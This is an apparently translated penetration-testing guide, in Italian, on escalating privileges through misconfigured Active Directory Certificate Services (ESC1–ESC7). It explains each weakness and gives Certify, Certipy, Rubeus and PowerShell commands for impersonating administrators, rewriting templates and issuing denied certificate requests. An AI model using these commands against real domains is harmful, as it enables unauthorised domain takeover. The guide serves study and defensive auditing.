# <span class="translation-source-anchor" id="ad-cs-domain-escalation"></span>Escalation di dominio AD CS

{{#include ../../../banners/hacktricks-training.md}}


**Questa è una sintesi delle sezioni sulle tecniche di escalation degli articoli:**

- [https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)<sup>[[6]](#references)</sup>
- [https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)<sup>[[7]](#references)</sup>
- [https://github.com/ly4k/Certipy](https://github.com/ly4k/Certipy)

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1"></span>Modelli di certificato configurati in modo errato - ESC1

### <span class="translation-source-anchor" id="explanation"></span>Spiegazione

### <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc1-explained"></span>Modelli di certificato configurati in modo errato - spiegazione di ESC1

- **L'autorità di certificazione aziendale concede i diritti di registrazione agli utenti con privilegi limitati.**
- **Non è richiesta l'approvazione del responsabile.**
- **Non sono necessarie firme del personale autorizzato.**
- **I descrittori di sicurezza dei modelli di certificato sono eccessivamente permissivi e consentono agli utenti con privilegi limitati di ottenere i diritti di registrazione.**
- **I modelli di certificato sono configurati per definire EKU che facilitano l'autenticazione:**
  - Sono inclusi identificatori Extended Key Usage (EKU) come Client Authentication (OID 1.3.6.1.5.5.7.3.2), PKINIT Client Authentication (1.3.6.1.5.2.3.4), Smart Card Logon (OID 1.3.6.1.4.1.311.20.2.2), Any Purpose (OID 2.5.29.37.0) o nessun EKU (SubCA).
- **Il modello consente ai richiedenti di includere un subjectAltName nella richiesta di firma del certificato (CSR):**
  - Se presente, Active Directory (AD) dà priorità al subjectAltName (SAN) nel certificato per la verifica dell'identità. Ciò significa che, specificando il SAN in una CSR, è possibile richiedere un certificato per impersonare qualsiasi utente (ad esempio, un amministratore di dominio). La possibilità per il richiedente di specificare un SAN è indicata nell'oggetto AD del modello di certificato tramite la proprietà `mspki-certificate-name-flag`. Questa proprietà è una maschera di bit e la presenza del flag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` consente al richiedente di specificare il SAN.

> [!CAUTION]
> Queste impostazioni identificano un possibile modello ESC1, non un percorso di impersonificazione completato. Verifica che il principal di destinazione possa registrarsi presso una CA che pubblica il modello, che la registrazione presso la CA sia consentita e che il certificato rilasciato soddisfi le regole di mapping SID avanzato dell'endpoint di autenticazione. I KDC aggiornati possono rifiutare un UPN richiesto se il SID del certificato non corrisponde a quello della destinazione; consulta [le indicazioni di Microsoft sul mapping dei certificati](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

I diritti di registrazione concessi a **Domain Computers** possono rendere idonea un'identità computer predisposta, anche se l'utente originale non può registrarsi. Valuta separatamente i diritti del principal computer. Prima di inviare una richiesta, controlla `msPKI-Minimal-Key-Size`: un modello che richiede chiavi RSA a 4096 bit rifiuta il valore predefinito di 2048 bit del client. Un SID di destinazione fornito nella richiesta può risolvere una mancata corrispondenza del SID solo se la CA e il KDC accettano il certificato risultante e il relativo mapping; né i flag del modello né un ACE Enroll, da soli, lo dimostrano.

Questa funzionalità è talvolta abilitata per supportare la generazione al volo di certificati HTTPS o host da parte di prodotti o servizi di distribuzione, oppure per mancanza di consapevolezza.

È stato osservato che la creazione di un certificato con questa opzione genera un avviso, a differenza di quanto avviene quando un modello di certificato esistente (come il modello `WebServer`, con `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT` abilitato) viene duplicato e quindi modificato per includere un OID di autenticazione.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="abuse"></span>Abuso

Per **individuare i modelli di certificato vulnerabili** è possibile eseguire:

```bash
Certify.exe find /vulnerable
certipy find -username john@corp.local -password Passw0rd -dc-ip 172.16.126.128
```

Per **sfruttare questa vulnerabilità e impersonare un amministratore** si potrebbe eseguire:

```bash
# Impersonate by setting SAN to a target principal (UPN or sAMAccountName)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator@corp.local

# Optionally pin the target's SID into the request (post-2022 SID mapping aware)
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator /sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Some CAs accept an otherName/URL SAN attribute carrying the SID value as well
Certify.exe request /ca:dc.domain.local-DC-CA /template:VulnTemplate /altname:administrator \
  /url:tag:microsoft.com,2022-09-14:sid:S-1-5-21-1111111111-2222222222-3333333333-500

# Certipy equivalent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' \
  -template 'ESC1' -upn 'administrator@corp.local'
```

Quindi è possibile convertire il **certificato generato nel formato `.pfx`** e usarlo per **autenticarsi di nuovo con Rubeus o certipy** :<sup>[[5]](#references)</sup>

```bash
Rubeus.exe asktgt /user:localdomain /certificate:localadmin.pfx /password:password123! /ptt
certipy auth -pfx 'administrator.pfx' -username 'administrator' -domain 'corp.local' -dc-ip 172.16.19.100
```

I binari di Windows "Certreq.exe" e "Certutil.exe" possono essere usati per generare il PFX: https://gist.github.com/b4cktr4ck2/95a9b908e57460d9958e8238f85ef8ee

L'enumerazione dei modelli di certificato nello schema di configurazione della foresta AD, in particolare di quelli che non richiedono approvazione o firme e che dispongono di un EKU Client Authentication o Smart Card Logon, e per i quali è abilitato il flag `CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`, può essere eseguita tramite la seguente query LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=1.3.6.1.4.1.311.20.2.2)(pkiextendedkeyusage=1.3.6.1.5.5.7.3.2)(pkiextendedkeyusage=1.3.6.1.5.2.3.4)(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*)))(mspkicertificate-name-flag:1.2.840.113556.1.4.804:=1))
```

## <span class="translation-source-anchor" id="misconfigured-certificate-templates---esc2"></span>Modelli di certificato configurati in modo errato - ESC2

### <span class="translation-source-anchor" id="explanation-1"></span>Spiegazione

Il secondo scenario di abuso è una variante del primo:

1. La CA aziendale concede agli utenti con privilegi limitati i diritti di registrazione.
2. Il requisito di approvazione del responsabile è disabilitato.
3. Non è richiesta la presenza di firme autorizzate.
4. Un descrittore di sicurezza eccessivamente permissivo sul modello di certificato concede agli utenti con privilegi limitati i diritti di registrazione dei certificati.
5. **Il modello di certificato è configurato per includere l'EKU Any Purpose o nessun EKU.**

L'**EKU Any Purpose** consente a un aggressore di ottenere un certificato per **qualsiasi scopo**, inclusi l'autenticazione client, l'autenticazione server, la firma del codice e così via. Per sfruttare questo scenario è possibile utilizzare la stessa **tecnica impiegata per ESC3** .

I certificati **senza EKU**, che fungono da certificati CA subordinati, possono essere sfruttati per **qualsiasi scopo** e possono **anche essere usati per firmare nuovi certificati**. Pertanto, un aggressore potrebbe specificare EKU o campi arbitrari nei nuovi certificati utilizzando un certificato CA subordinato.

Tuttavia, i nuovi certificati creati per l'**autenticazione di dominio** non funzioneranno se la CA subordinata non è considerata attendibile dall'oggetto **`NTAuthCertificates`** , che è l'impostazione predefinita. Ciononostante, un aggressore può comunque creare **nuovi certificati con qualsiasi EKU** e valori arbitrari. Questi potrebbero essere **sfruttati** per un'ampia gamma di scopi (ad esempio, firma del codice, autenticazione server e così via) e avere implicazioni significative per altre applicazioni della rete, come SAML, AD FS o IPSec.<sup>[[6]](#references)</sup>

Per enumerare i modelli che corrispondono a questo scenario nello schema di configurazione della foresta AD, è possibile eseguire la seguente query LDAP:

```
(&(objectclass=pkicertificatetemplate)(!(mspki-enrollmentflag:1.2.840.113556.1.4.804:=2))(|(mspki-ra-signature=0)(!(mspki-rasignature=*)))(|(pkiextendedkeyusage=2.5.29.37.0)(!(pkiextendedkeyusage=*))))
```

## <span class="translation-source-anchor" id="misconfigured-enrolment-agent-templates---esc3"></span>Modelli di agente di registrazione configurati in modo errato - ESC3

### <span class="translation-source-anchor" id="explanation-2"></span>Spiegazione

Questo scenario è simile al primo e al secondo, ma **abusando di** un **EKU diverso** (Certificate Request Agent) e di **2 modelli diversi** (quindi con 2 serie di requisiti),

L'**EKU Certificate Request Agent** (OID 1.3.6.1.4.1.311.20.2.1), noto come **Enrollment Agent** nella documentazione Microsoft, consente a un'entità di **richiedere** un **certificato** **per conto di un altro utente**.

L'**«agente di registrazione»** richiede un certificato usando un **modello** di questo tipo e usa il **certificato risultante per controfirmare una CSR per conto dell'altro utente**. Quindi **invia** la **CSR controfirmata** alla CA, richiedendo un certificato tramite un **modello** che **consente la «registrazione per conto di»**, e la CA restituisce un **certificato appartenente all'«altro» utente**.<sup>[[6]](#references)</sup>

**Requisiti 1:**

- La CA aziendale concede i diritti di registrazione a utenti con privilegi limitati.
- Il requisito di approvazione del responsabile è omesso.
- Non è richiesto che le firme siano autorizzate.
- Il descrittore di sicurezza del modello di certificato è eccessivamente permissivo e concede diritti di registrazione a utenti con privilegi limitati.
- Il modello di certificato include l'EKU Certificate Request Agent, che consente di richiedere certificati basati su altri modelli per conto di altre entità.

**Requisiti 2:**

- La CA aziendale concede diritti di registrazione a utenti con privilegi limitati.
- L'approvazione del responsabile viene aggirata.
- Un modello di destinazione di versione 1 può accettare un agente di registrazione senza i più recenti controlli granulari sui criteri di rilascio; per la versione 2 o successive, valutare i requisiti di rilascio dei criteri applicativi e le firme autorizzate, anziché escludere il modello basandosi solo sulla versione.
- Un EKU definito nel modello di certificato consente l'autenticazione nel dominio.
- Le restrizioni per gli agenti di registrazione non sono applicate sulla CA.

Anche il modello di destinazione deve essere pubblicato dalla CA scelta, consentire la registrazione dell'account di destinazione e supportare l'uso previsto per l'autenticazione nel dominio. Verificare gli attributi subject/SAN richiesti per quell'account; ad esempio, un modello che ricava l'indirizzo email del subject da AD non può rilasciare un certificato per un account privo del valore `mail` richiesto. Un certificato dell'agente da solo non soddisfa questi requisiti del modello di destinazione.

### <span class="translation-source-anchor" id="abuse-1"></span>Abuso

È possibile abusare di questo scenario usando [**Certify**](https://github.com/GhostPack/Certify) o [**Certipy**](https://github.com/ly4k/Certipy):<sup>[[4]](#references)</sup>

```bash
# Request an enrollment agent certificate
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:Vuln-EnrollmentAgent
certipy req -username john@corp.local -password Passw0rd! -target-ip ca.corp.local' -ca 'corp-CA' -template 'templateName'

# Enrollment agent certificate to issue a certificate request on behalf of
# another user to a template that allow for domain authentication
Certify.exe request /ca:DC01.DOMAIN.LOCAL\DOMAIN-CA /template:User /onbehalfof:CORP\itadmin /enrollment:enrollmentcert.pfx /enrollcertpwd:asdf
certipy req -username john@corp.local -password Pass0rd! -target-ip ca.corp.local -ca 'corp-CA' -template 'User' -on-behalf-of 'corp\administrator' -pfx 'john.pfx'

# Use Rubeus with the certificate to authenticate as the other user
Rubeu.exe asktgt /user:CORP\itadmin /certificate:itadminenrollment.pfx /password:asdf
```

Le CA aziendali possono limitare gli **utenti** autorizzati a **ottenere** un **certificato di agente di registrazione**, i modelli per i quali gli **agenti** di registrazione possono richiedere certificati e gli **account** per conto dei quali l'agente di registrazione può operare. Si ottiene aprendo **lo snap-in** `certsrc.msc`, **facendo clic con il pulsante destro del mouse sulla CA**, **facendo clic su Proprietà** e poi **passando** alla scheda «Agenti di registrazione».

Tuttavia, si osserva che l'impostazione **predefinita** per le CA è «**Non limitare gli agenti di registrazione**». Quando gli amministratori abilitano la restrizione sugli agenti di registrazione, impostandola su «Limita gli agenti di registrazione», la configurazione predefinita resta estremamente permissiva. Consente a **Tutti** di registrarsi in tutti i modelli come chiunque.

### <span class="translation-source-anchor" id="windows-only-powershell-pocs-with-certi-bhai"></span>PoC PowerShell solo per Windows con Certi-Bhai

[**Certi-Bhai**](https://github.com/incredibleindishell/Certi-Bhai) esegue gli esercizi ESC1 e ESC2/ESC3 senza Certify o Certipy. Gli script creano una chiave RSA esportabile a 2048 bit con l'API COM `X509Enrollment`, generano una richiesta PKCS#10, individuano tramite LDAP il primo `pKIEnrollmentService`, la inviano tramite `CertificateAuthority.Request`, installano la risposta in `Cert:\CurrentUser\My` ed esportano un PFX codificato in Base64. Lo script ESC1 aggiunge un SAN UPN scelto dall'aggressore (`XCN_CERT_ALT_NAME_USER_PRINCIPLE_NAME`, valore `0xb`), mentre gli script ESC2/ESC3 usano il primo certificato per firmare una richiesta PKCS#7 per conto terzi.<sup>[[27]](#references)</sup>

```powershell
# ESC1: supply the identity in the subject and UPN SAN
.\ESC1\esc1.ps1 -subjectName "CN=Administrator,CN=Users,DC=corp,DC=local" `
  -altName "administrator@corp.local" -templateName "VulnESC1" -pfxPass "PfxPass!"

# ESC2/ESC3: obtain an agent-capable certificate, then enroll for the target
.\ESC3\esc3_working.ps1 -templateName "VulnEnrollmentAgent" `
  -target_user "administrator" -domain "CORP" -pfxPass "PfxPass!"
```

Gli script mostrano il valore Base64 del **PFX**, che include la chiave privata, pronto per essere usato direttamente con Rubeus. Non sostituirlo con `[Convert]::ToBase64String($cert.RawData)`: `RawData` codifica solo il certificato pubblico e non può firmare la richiesta PKINIT.<sup>[[5]](#references)[[27]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:administrator /certificate:<BASE64_PFX> /password:PfxPass! /nowrap
```

## <span class="translation-source-anchor" id="vulnerable-certificate-template-access-control---esc4"></span>Controllo degli accessi vulnerabile sui modelli di certificato - ESC4

### <span class="translation-source-anchor" id="explanation-3"></span>**Spiegazione**

Il **descrittore di sicurezza** sui **modelli di certificato** definisce le **autorizzazioni** di cui dispongono specifici **principali AD** sul modello.

Se un **aggressore** dispone delle **autorizzazioni** necessarie per **modificare** un **modello** e **introdurre** una qualsiasi delle **configurazioni errate sfruttabili** descritte nelle **sezioni precedenti**, è possibile agevolare l'escalation dei privilegi.

Tra le autorizzazioni rilevanti applicabili ai modelli di certificato figurano:<sup>[[6]](#references)</sup>

- **Proprietario:** concede il controllo implicito sull'oggetto, consentendo di modificarne qualsiasi attributo.
- **FullControl:** consente il controllo completo dell'oggetto, inclusa la possibilità di modificarne qualsiasi attributo.
- **WriteOwner:** consente di modificare il proprietario dell'oggetto impostando un principale sotto il controllo dell'aggressore.
- **WriteDacl:** consente di modificare i controlli di accesso, con la possibilità di concedere all'aggressore FullControl.
- **WriteProperty:** autorizza la modifica di qualsiasi proprietà dell'oggetto.

Esamina anche la DACL sul contenitore `CN=Certificate Templates,CN=Public Key Services,CN=Services,...`. Un ACE `CreateChild` applicabile, limitato alla classe [`pKICertificateTemplate`](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adsc/db4b45f7-e57a-4ae1-9b8f-1b107b69d98c), oppure un controllo completo esteso, è un'opzione da valutare per creare un nuovo oggetto modello. [Microsoft documenta](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-wcce/9279abb2-3dfa-4631-845c-43c187ac4b44) che il contenitore ospita questi oggetti modello. Prima di determinare se la creazione è effettivamente possibile, esamina gli ACE di negazione corrispondenti e l'ereditarietà. Un modello creato non rilascia di per sé un certificato: una CA deve pubblicarlo, il principal richiedente deve disporre dell’accesso all’iscrizione e il certificato deve essere associato all’identità prevista nell’endpoint di autenticazione.

### <span class="translation-source-anchor" id="abuse-2"></span>Abuso

Per individuare i principal con autorizzazioni di modifica sui modelli e su altri oggetti PKI, eseguire l’enumerazione con Certify:

```bash
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /domain:corp.local /showAdmins
```

Un esempio di escalation dei privilegi simile a quello precedente:

<figure><img src="../../../images/image (814).png" alt=""><figcaption></figcaption></figure>

ESC4 si verifica quando un utente dispone di privilegi di scrittura su un modello di certificato. Ad esempio, è possibile sfruttare questa condizione per sovrascrivere la configurazione del modello e renderlo vulnerabile a ESC1.

Un modello che consente già all’utente che lo richiede di specificare il soggetto, ma prevede solo l’utilizzo per l’autenticazione del server, non è di per sé un modello per l’accesso degli utenti. Con diritti effettivi di controllo del modello, un utente malintenzionato potrebbe modificare gli EKU di autenticazione o i criteri applicativi prima di richiedere un certificato; [Microsoft documenta la funzione di accesso dell’EKU Smartcard Logon](https://learn.microsoft.com/en-us/windows-server/identity/ad-cs/certificate-template-concepts). Verificare che una CA pubblichi il modello modificato, che il richiedente possa iscriversi, che i requisiti di approvazione e firma siano soddisfatti e che il certificato rilasciato sia associato all’account previsto. In particolare, i [controller di dominio con patch e in modalità Full Enforcement](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) rifiutano i certificati privi di un’associazione forte; aggiungere l’UPN dell’account bersaglio a una richiesta non aggira tale requisito.

Come si vede nel percorso qui sopra, solo `JOHNPC` dispone di questi privilegi, ma il nostro utente `JOHN` ha il nuovo collegamento `AddKeyCredentialLink` a `JOHNPC`. Poiché questa tecnica è correlata ai certificati, ho implementato anche questo attacco, noto come [Shadow Credentials](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab).<sup>[[8]](#references)</sup> Ecco una breve anteprima del comando `shadow auto` di Certipy, che recupera l’hash NT della vittima.

```bash
certipy shadow auto 'corp.local/john:Passw0rd!@dc.corp.local' -account 'johnpc'
```

**Certipy** può sovrascrivere la configurazione di un modello di certificato con un singolo comando. Per **impostazione predefinita**, Certipy **sovrascrive** la configurazione per renderla **vulnerabile a ESC1**. Possiamo anche specificare il parametro **`-save-old` per salvare la vecchia configurazione**, utile per **ripristinare** la configurazione dopo l’attacco.

```bash
# Make template vuln to ESC1
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -save-old

# Exploit ESC1
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template ESC4-Test -upn administrator@corp.local

# Restore config
certipy template -username john@corp.local -password Passw0rd -template ESC4-Test -configuration ESC4-Test.json
```

## <span class="translation-source-anchor" id="vulnerable-pki-object-access-control---esc5"></span>Controllo degli accessi agli oggetti PKI vulnerabile - ESC5

### <span class="translation-source-anchor" id="explanation-4"></span>Spiegazione

L’ampia rete di relazioni interconnesse basate su ACL, che comprende diversi oggetti oltre ai modelli di certificato e all’autorità di certificazione, può influire sulla sicurezza dell’intero sistema AD CS. Tra questi oggetti, che possono incidere in modo significativo sulla sicurezza, figurano:

- L’oggetto computer AD del server CA, che potrebbe essere compromesso tramite meccanismi come S4U2Self o S4U2Proxy.
- Il server RPC/DCOM del server CA.
- Qualsiasi oggetto AD discendente o contenitore all’interno del percorso specifico del contenitore `CN=Public Key Services,CN=Services,CN=Configuration,DC=<DOMAIN>,DC=<COM>`. Questo percorso include, a titolo esemplificativo ma non esaustivo, contenitori e oggetti quali il contenitore Certificate Templates, il contenitore Certification Authorities, l’oggetto NTAuthCertificates e il contenitore Enrollment Services.

La sicurezza del sistema PKI può essere compromessa se un utente malintenzionato con privilegi limitati riesce a ottenere il controllo di uno qualsiasi di questi componenti critici.<sup>[[6]](#references)</sup>

## EDITF_ATTRIBUTESUBJECTALTNAME2 - ESC6

### <span class="translation-source-anchor" id="explanation-5"></span>Spiegazione

L’argomento trattato nel [**post di CQure Academy**](https://cqureacademy.com/blog/enhanced-key-usage) affronta anche le implicazioni del flag **`EDITF_ATTRIBUTESUBJECTALTNAME2`** , come descritto da Microsoft. Questa configurazione, quando attivata su un’autorità di certificazione (CA), consente di includere **valori definiti dall’utente** nel **nome alternativo del soggetto** per **qualsiasi richiesta**, comprese quelle create da Active Directory®. Di conseguenza, questa impostazione consente a un **intruso** di ottenere un certificato tramite **qualsiasi modello** configurato per l’**autenticazione** del dominio, in particolare quelli che consentono agli utenti **senza privilegi** di richiedere certificati, come il modello standard Utente. Di conseguenza, è possibile ottenere un certificato che consente all’intruso di autenticarsi come amministratore del dominio o come **qualsiasi altra identità attiva** nel dominio.<sup>[[9]](#references)</sup>

**Nota**: l’approccio per aggiungere **nomi alternativi** a una richiesta di firma del certificato (CSR) tramite l’argomento `-attrib "SAN:"` in `certreq.exe` (denominato «coppie nome-valore») è **diverso** dalla strategia di sfruttamento dei SAN in ESC1. La differenza consiste nel **modo in cui vengono incapsulate le informazioni dell’account**: in un attributo del certificato, anziché in un’estensione.

### <span class="translation-source-anchor" id="abuse-3"></span>Abuso

Per verificare se l’impostazione è attivata, le organizzazioni possono utilizzare il comando seguente con `certutil.exe`:

```bash
certutil -config "CA_HOST\CA_NAME" -getreg "policy\EditFlags"
```

Questa operazione utilizza essenzialmente l’**accesso remoto al registro**; un approccio alternativo potrebbe quindi essere:

```bash
reg.exe query \\<CA_SERVER>\HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration\<CA_NAME>\PolicyModules\CertificateAuthority_MicrosoftDefault.Policy\ /v EditFlags
```

Strumenti come [**Certify**](https://github.com/GhostPack/Certify) e [**Certipy**](https://github.com/ly4k/Certipy) sono in grado di rilevare questa configurazione errata e sfruttarla:<sup>[[4]](#references)</sup>

```bash
# Detect vulnerabilities, including this one
Certify.exe find

# Exploit vulnerability
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:User /altname:localadmin
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template User -upn administrator@corp.local
```

Per modificare queste impostazioni, se si dispone dei diritti di **amministratore di dominio** o equivalenti, è possibile eseguire il comando seguente da qualsiasi workstation:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2
```

Per disattivare questa configurazione nel proprio ambiente, è possibile rimuovere il flag con:

```bash
certutil -config "CA_HOST\CA_NAME" -setreg policy\EditFlags -EDITF_ATTRIBUTESUBJECTALTNAME2
```

> [!WARNING]
> Dopo gli aggiornamenti di sicurezza di maggio 2022, i nuovi **certificati** emessi includeranno un’**estensione di sicurezza** contenente la proprietà **`objectSid` del richiedente**. Per ESC1, questo SID deriva dal SAN specificato. Per **ESC6**, invece, il SID corrisponde a quello dell’**`objectSid` del richiedente**, non al SAN.\
> Per sfruttare ESC6, è necessario che il sistema sia vulnerabile a ESC10 (associazioni di certificati deboli), che assegna la priorità al **SAN rispetto alla nuova estensione di sicurezza**.

## <span class="translation-source-anchor" id="vulnerable-certificate-authority-access-control---esc7"></span>Controllo degli accessi vulnerabile dell’autorità di certificazione - ESC7

### <span class="translation-source-anchor" id="attack-1"></span>Attacco 1

#### <span class="translation-source-anchor" id="explanation-6"></span>Spiegazione

Il controllo degli accessi a un’autorità di certificazione è gestito tramite un insieme di autorizzazioni che regolano le operazioni della CA. È possibile visualizzare queste autorizzazioni accedendo a `certsrv.msc`, facendo clic con il pulsante destro del mouse su una CA, selezionando Proprietà e quindi aprendo la scheda Sicurezza. Inoltre, è possibile enumerare le autorizzazioni utilizzando il modulo PSPKI con comandi come:

```bash
Get-CertificationAuthority -ComputerName dc.domain.local | Get-CertificationAuthorityAcl | select -expand Access
```

Ciò fornisce informazioni sui diritti principali, ovvero **`ManageCA`** e **`ManageCertificates`**, che corrispondono rispettivamente ai ruoli di “amministratore CA” e “gestore dei certificati”.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-4"></span>Abuso

Disporre dei diritti **`ManageCA`** su un'autorità di certificazione consente all'entità di modificare le impostazioni da remoto usando PSPKI. Ciò include l'attivazione o la disattivazione del flag **`EDITF_ATTRIBUTESUBJECTALTNAME2`** per consentire la specifica del SAN in qualsiasi modello, un aspetto fondamentale per l'escalation di dominio.

È possibile semplificare questo processo usando il cmdlet **Enable-PolicyModuleFlag** di PSPKI, che consente di apportare modifiche senza interagire direttamente con l'interfaccia grafica.

Il possesso dei diritti **`ManageCertificates`** consente di approvare le richieste in sospeso, eludendo di fatto la protezione "approvazione del gestore dei certificati CA".

È possibile usare una combinazione dei moduli **Certify** e **PSPKI** per richiedere, approvare e scaricare un certificato:

```bash
# Request a certificate that will require an approval
Certify.exe request /ca:dc.domain.local\theshire-DC-CA /template:ApprovalNeeded
[...]
[*] CA Response      : The certificate is still pending.
[*] Request ID       : 336
[...]

# Use PSPKI module to approve the request
Import-Module PSPKI
Get-CertificationAuthority -ComputerName dc.domain.local | Get-PendingRequest -RequestID 336 | Approve-CertificateRequest

# Download the certificate
Certify.exe download /ca:dc.domain.local\theshire-DC-CA /id:336
```

### <span class="translation-source-anchor" id="attack-2"></span>Attacco 2

#### <span class="translation-source-anchor" id="explanation-7"></span>Spiegazione

> [!WARNING]
> Nel **precedente attacco** , le autorizzazioni **`Manage CA`** sono state usate per **abilitare** il flag **EDITF_ATTRIBUTESUBJECTALTNAME2** ed eseguire l'**attacco ESC6**, ma ciò non avrà effetto finché il servizio CA (`CertSvc`) non verrà riavviato. Quando un utente dispone del diritto di accesso `Manage CA`, gli è anche consentito **riavviare il servizio**. Tuttavia, **ciò non significa che l'utente possa riavviare il servizio da remoto**. Inoltre, a causa degli aggiornamenti di sicurezza di maggio 2022, nella maggior parte degli ambienti aggiornati E**SC6 potrebbe non funzionare immediatamente** .

Pertanto, viene presentato qui un altro attacco.

Perquisites:

- Solo l'autorizzazione **`ManageCA`**
- Autorizzazione **`Manage Certificates`** (concedibile da **`ManageCA`**)
- Il modello di certificato **`SubCA`** deve essere **abilitato** (può essere abilitato da **`ManageCA`**)

La tecnica si basa sul fatto che gli utenti con i diritti di accesso `Manage CA` _e_ `Manage Certificates` possono **rilasciare richieste di certificato non riuscite**. Il modello di certificato **`SubCA`** è **vulnerabile a ESC1**, ma **solo gli amministratori** possono iscriversi al modello. Pertanto, un **utente** può **richiedere** l'iscrizione a **`SubCA`** — richiesta che verrà **negata** — ma **successivamente il gestore rilascerà comunque il certificato**.<sup>[[6]](#references)</sup>

#### <span class="translation-source-anchor" id="abuse-5"></span>Abuso

È possibile **concedersi il diritto di accesso `Manage Certificates`** aggiungendo il proprio utente come nuovo responsabile.

```bash
certipy ca -ca 'corp-DC-CA' -add-officer john -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully added officer 'John' on 'corp-DC-CA'
```

Il modello **`SubCA`** può essere **abilitato sulla CA** con il parametro `-enable-template`. Per impostazione predefinita, il modello `SubCA` è abilitato.

```bash
# List templates
certipy ca -username john@corp.local -password Passw0rd! -target-ip ca.corp.local -ca 'corp-CA' -enable-template 'SubCA'
## If SubCA is not there, you need to enable it

# Enable SubCA
certipy ca -ca 'corp-DC-CA' -enable-template SubCA -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully enabled 'SubCA' on 'corp-DC-CA'
```

Se abbiamo soddisfatto i prerequisiti per questo attacco, possiamo iniziare **richiedendo un certificato basato sul modello `SubCA`**.

**Questa richiesta verrà rifiutata**, ma salveremo la chiave privata e annoteremo l'ID della richiesta.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -template SubCA -upn administrator@corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[-] Got error while trying to request certificate: code: 0x80094012 - CERTSRV_E_TEMPLATE_DENIED - The permissions on the certificate template do not allow the current user to enroll for this type of certificate.
[*] Request ID is 785
Would you like to save the private key? (y/N) y
[*] Saved private key to 785.key
[-] Failed to request certificate
```

Grazie ai nostri diritti **`Manage CA` e `Manage Certificates`**, possiamo quindi **emettere la richiesta di certificato non riuscita** con il comando `ca` e il parametro `-issue-request <request ID>`.

```bash
certipy ca -ca 'corp-DC-CA' -issue-request 785 -username john@corp.local -password Passw0rd
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Successfully issued certificate
```

Infine, possiamo **recuperare il certificato emesso** con il comando `req` e il parametro `-retrieve <request ID>`.

```bash
certipy req -username john@corp.local -password Passw0rd -ca corp-DC-CA -target ca.corp.local -retrieve 785
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Rerieving certificate with ID 785
[*] Successfully retrieved certificate
[*] Got certificate with UPN 'administrator@corp.local'
[*] Certificate has no object SID
[*] Loaded private key from '785.key'
[*] Saved certificate and private key to 'administrator.pfx'
```

### <span class="translation-source-anchor" id="attack-3--manage-certificates-extension-abuse-setextension"></span>Attacco 3 – Abuso dell'estensione Manage Certificates (SetExtension)

#### <span class="translation-source-anchor" id="explanation-8"></span>Spiegazione

Oltre ai classici abusi ESC7 (abilitare gli attributi EDITF o approvare le richieste in sospeso), **Certify 2.0** ha rivelato una primitiva completamente nuova che richiede soltanto il ruolo *Manage Certificates* (ovvero **Certificate Manager / Officer**) sulla CA aziendale.<sup>[[3]](#references)</sup>

Il metodo RPC `ICertAdmin::SetExtension` può essere eseguito da qualsiasi entità che disponga del diritto *Manage Certificates*.  Sebbene il metodo fosse tradizionalmente usato dalle CA legittime per aggiornare le estensioni delle richieste **in sospeso** , un aggressore può abusarne per **aggiungere un'estensione del certificato non predefinita** (ad esempio, un OID personalizzato di Certificate Issuance Policy come `1.1.1.1`) a una richiesta in attesa di approvazione.

Poiché il modello preso di mira **non definisce un valore predefinito per tale estensione**, la CA NON sovrascriverà il valore controllato dall'aggressore quando la richiesta verrà infine emessa. Il certificato risultante conterrà quindi un'estensione scelta dall'aggressore, che può:

* Soddisfare i requisiti di Application Policy / Issuance Policy di altri modelli vulnerabili (con conseguente escalation dei privilegi).
* Inserire EKU o policy aggiuntive che conferiscono al certificato una fiducia inaspettata nei sistemi di terze parti.

